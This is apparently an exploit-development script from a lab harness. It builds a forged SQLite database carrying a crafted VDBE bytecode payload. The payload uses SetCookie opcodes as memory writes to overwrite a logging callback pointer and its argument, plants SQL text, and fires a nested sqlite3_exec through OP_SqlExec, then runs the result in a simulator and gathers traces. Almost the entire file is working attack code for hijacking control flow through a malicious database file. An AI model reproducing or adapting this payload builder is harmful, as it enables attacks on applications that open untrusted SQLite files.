#!/usr/bin/env python3
"""exp_sqlx.py - lab runs of the OP_SqlExec payload (same 901-byte VDBE payload
as agents/sqllog-lab) with a trace of the nested sqlite3_exec() (NB_SQLEXEC).

Usage:
  python3 exp_sqlx.py TAG --sql "SELECT 1" [--n-text PATH] [--no-dump]

--n-text PATH : rebuild the forged main DB with table n(x) holding two TEXT
values ('<PATH>', 'x') instead of the two integers (for ATTACH(SELECT*FROM n)).
"""
import os, sys, shutil, subprocess, argparse
os.environ.setdefault('WORK', '/tmp/sqlexec-surface-lab')

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import common, gen_ff  # noqa: E402
import mkprog  # noqa: E402
from mkprog import op, check_framing  # noqa: E402


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'little'), 'big')


def make_payload_sqlexec(T, xsqllog, pArg, sql_text, halt_rc=0, halt_p2=0):
    """Same as agents/sqllog-lab/exp_sqllog.make_payload_sqlexec."""
    pa = common.probe()
    buf = pa['sql_text']
    assert buf & 3 == 0, hex(buf)
    sb = bytes(sql_text, 'ascii') + b'\x00'
    n4 = (len(sb) + 3) // 4
    sb = sb.ljust(n4 * 4, b'\x00')
    dwords = {4: xsqllog & 0xffffffff, 5: xsqllog >> 32,
              6: pArg & 0xffffffff, 7: pArg >> 32}
    order = [7, 6, 5, 4]
    ops = [op('Goto', p2=8) for _ in range(8)]
    ops.append(op('SetCookie', p1=2, p2=301, p3=bswap32((T - 36) & 0xffffffff)))
    for i in order:
        ops.append(op('SetCookie', p1=2, p2=i, p3=bswap32(dwords[i])))
    for k in range(n4):
        off = buf + 4 * k
        diff = off - T
        assert diff % 4 == 0
        p2 = diff // 4
        assert -2**31 <= p2 < 2**31
        w = int.from_bytes(sb[4*k:4*k+4], 'little')
        ops.append(op('SetCookie', p1=2, p2=p2, p3=bswap32(w)))
    ops.append(op('SqlExec', p1=0, p2=0, p3=0, p4type=-1, p4=buf))
    ops.append(op('Halt', p1=halt_rc, p2=halt_p2))
    return mkprog.make_payload(ops), dwords, order, n4


def build_db(tag, pay, n_text=None, view_sql=None):
    src = os.path.join(common.WORK, 'src_%s.db' % tag)
    db = os.path.join(common.WORK, '%s.db' % tag)
    common.gen_pw.build(src, pay, 42, 1016, None)
    if view_sql is None and n_text is None:
        gen_ff.build(src, db, [])
    elif view_sql is None:
        # local variant of gen_ff.build: table n(x) holds ('<n_text>', 'x')
        import gen_ff_text
        gen_ff_text.build(src, db, [], nrows=[(n_text,), ('x',)])
    else:
        import gen_ff_view
        nrows = [(n_text,), ('x',)] if n_text is not None else None
        gen_ff_view.build(src, db, [], nrows=nrows, view_sql=view_sql)
    return src, db


def run_sql(tag='t', sql_text='SELECT 1', arg=0x1122334455667788, hait_rc=0, halt_p2=0,
            n_text=None, dump=False, quiet=False, trace=1, env_extra=None, view_sql=None, cwd=None):
    pa = common.probe()
    T = pa['xlog']
    assert pa['xsqllog'] == T + 0x10 and pa['psqllogarg'] == T + 0x18
    target = pa['target']
    pay, dwords, order, n4 = make_payload_sqlexec(T, target, arg, sql_text)
    ok, est, out = check_framing(pay)
    nslots = len(pay)  # 901 bytes = 22.5 slots; report est
    src, db = build_db(tag, pay, n_text=n_text, view_sql=view_sql)
    outdb = os.path.join(common.WORK, 'o%s.db' % tag)
    ddir = os.path.join(common.WORK, 'dump_%s' % tag)
    if os.path.isdir(ddir):
        shutil.rmtree(ddir)
    env = dict(os.environ, NB_SQLLOG_TRACE=str(trace), NB_SETCOOKIE='1', NB_FTSTAB='1',
               NB_JOP_TRACE='1', NB_JOP_MAX='4', NB_SQLEXEC='1')
    if env_extra:
        env.update(env_extra)
    if dump:
        os.makedirs(ddir, exist_ok=True)
        env['NB_SQLLOG_DUMP'] = '1'
        env['NB_SQLLOG_DIR'] = ddir
    p = subprocess.run([common.SIM, 'run', db, outdb], capture_output=True, text=True,
                       env=env, timeout=180, cwd=cwd)
    logdir = os.path.join(HERE, 'logs')
    os.makedirs(logdir, exist_ok=True)
    open(os.path.join(logdir, '%s.err' % tag), 'w').write(p.stderr)
    open(os.path.join(logdir, '%s.out' % tag), 'w').write(p.stdout)
    res = {'tag': tag, 'sql': sql_text, 'exit': p.returncode, 'framing': ok, 'n4': n4,
           'sqlexec': [], 'hooks': [], 'summary': '', 'segv': '', 'vacuum': ''}
    for l in (p.stdout + '\n' + p.stderr).splitlines():
        if l.startswith('NB_SQLEXEC'):
            res['sqlexec'].append(l)
        if l.startswith('NBSQL_HOOK'):
            res['hooks'].append(l)
        if l.startswith('NBSQL_SUMMARY'):
            res['summary'] = l
        if l.startswith('NBSEGV '):
            res['segv'] = l
        if l.startswith('VACUUM main INTO'):
            res['vacuum'] = l
    if not quiet:
        print('T=%#x target=%#x arg=%#x buf=%#x sql=%r len=%d n4=%d framing=%s' % (
            T, target, arg, pa['sql_text'], sql_text, len(sql_text), n4, ok))
        print('=== %s exit=%d' % (tag, p.returncode))
        for l in res['sqlexec'] + res['hooks'] + [res['summary'], res['segv']]:
            if l:
                print('  ' + l[:400])
    return res


if __name__ == '__main__':
    ap = argparse.ArgumentParser()
    ap.add_argument('tag', nargs='?', default='t')
    ap.add_argument('--sql', required=True)
    ap.add_argument('--n-text', default=None)
    ap.add_argument('--dump', action='store_true')
    ap.add_argument('--no-trace', action='store_true')
    a = ap.parse_args()
    run_sql(a.tag, a.sql, n_text=a.n_text, dump=a.dump, trace=0 if a.no_trace else 1)
